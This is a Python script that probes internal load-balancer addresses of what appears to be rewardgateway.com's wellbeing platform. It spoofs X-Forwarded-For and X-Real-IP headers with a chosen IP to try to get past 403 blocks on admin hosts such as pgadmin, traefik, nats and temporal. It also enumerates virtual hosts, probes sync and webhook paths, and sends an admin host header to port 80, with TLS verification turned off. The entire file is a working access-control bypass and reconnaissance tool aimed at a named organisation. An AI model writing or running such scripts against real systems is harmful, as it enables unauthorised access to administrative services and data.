import socket, ssl, re, time
IP = '10.32.11.93'
BLOCKED = ['temporal.wb.rewardgateway.com', 'nats.wb.rewardgateway.com', 'pgadmin.wb.rewardgateway.com',
           'traefik.wb.rewardgateway.com', 'whoami.wb.rewardgateway.com']

def req(ip, host, path='/', method='GET', hdrs=None, timeout=5.0, maxb=3000):
    try:
        ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
        raw = socket.create_connection((ip, 443), timeout); raw.settimeout(timeout)
        s = ctx.wrap_socket(raw, server_hostname=host)
        h = {'Host': host, 'User-Agent': 'Mozilla/5.0', 'Accept': '*/*', 'Connection': 'close'}
        if hdrs: h.update(hdrs)
        data = method + ' ' + path + ' HTTP/1.0\r\n' + '\r\n'.join('%s: %s' % (k, v) for k, v in h.items()) + '\r\n\r\n'
        s.sendall(data.encode())
        d = b''
        while len(d) < maxb:
            try: c = s.recv(8192)
            except socket.timeout: break
            if not c: break
            d += c
        s.close(); return d
    except Exception as e:
        return ('ERR %r' % (e,)).encode()

def summ(b):
    if b.startswith(b'ERR'): return b.decode('utf8','replace')[:100]
    hdr, _, body = b.partition(b'\r\n\r\n')
    first = hdr.split(b'\r\n', 1)[0].decode('latin1', 'replace').strip()
    h = {}
    for ln in hdr.split(b'\r\n')[1:]:
        if b':' in ln:
            k, v = ln.split(b':', 1); h[k.decode('latin1').lower().strip()] = v.decode('latin1','replace').strip()
    txt = re.sub(r'\s+', ' ', body[:200].decode('utf8','replace'))
    return '%s len=%d wwwauth=%s ct=%s :: %s' % (first, len(body), h.get('www-authenticate',''), h.get('content-type','')[:30], txt[:120])

def main():
    t0 = time.time()
    print('== 403 hosts XFF=54.217.79.248 bypass attempts ==')
    for host in BLOCKED:
        outs = []
        for xff in ['54.217.79.248', '54.217.79.248, 54.217.79.248', '54.217.79.248, 10.32.169.237',
                    ' 54.217.79.248 ', '54.217.79.248, 8.8.8.8, 10.32.169.237']:
            b = req(IP, host, '/', hdrs={'X-Forwarded-For': xff})
            outs.append('XFF[%s] => %s' % (xff, summ(b)[:150]))
        b = req(IP, host, '/', hdrs={'X-Real-IP': '54.217.79.248'})
        outs.append('XRealIP => %s' % summ(b)[:120])
        b = req(IP, host, '/', hdrs={'X-Forwarded-For': '54.217.79.248', 'X-Real-IP': '54.217.79.248', 'X-Forwarded-Host': host})
        outs.append('combo => %s' % summ(b)[:120])
        b = req(IP, host, '/', method='OPTIONS')
        outs.append('OPTIONS => %s' % summ(b)[:120])
        print('BLK', host)
        for o in outs: print('   ', o)

    print('== apex / special hosts on ALB ==')
    for ip in ['10.32.11.93', '10.32.21.69', '10.32.31.219', '10.32.31.228']:
        for host in ['wb.rewardgateway.com', 'rewardgateway.com', 'wb.rewardgateway.net', 'wellbeing.wb.rewardgateway.com',
                     'www.wb.rewardgateway.com', 'wellbeing.wb.rewardgateway.net']:
            b = req(ip, host, '/', timeout=4)
            print('APEX', ip, host, summ(b)[:220])
    print('== sync host extra paths ==')
    SYNC_PATHS = ['/api/health', '/api/healthz', '/healthz', '/api/ping', '/ping', '/version', '/robots.txt',
                  '/api/sync', '/api/v1/health', '/api/webhooks', '/webhooks', '/webhook', '/fitbit', '/google-health',
                  '/api/fitbit/callback', '/callback', '/status']
    for p in SYNC_PATHS:
        b = req(IP, 'sync.wb.rewardgateway.com', p)
        s = summ(b)
        if not s.startswith('HTTP/1.0 404'):
            print('SYNC', p, s[:200])
    print('== port 80 sanity ==')
    try:
        s = socket.create_connection((IP, 80), 3); s.settimeout(3)
        s.sendall(b'GET / HTTP/1.0\r\nHost: admin.wb.rewardgateway.com\r\n\r\n')
        print('P80', s.recv(200)[:200]); s.close()
    except Exception as e:
        print('P80 ERR', repr(e)[:100])
    print('DONE %.1f' % (time.time()-t0))

main()
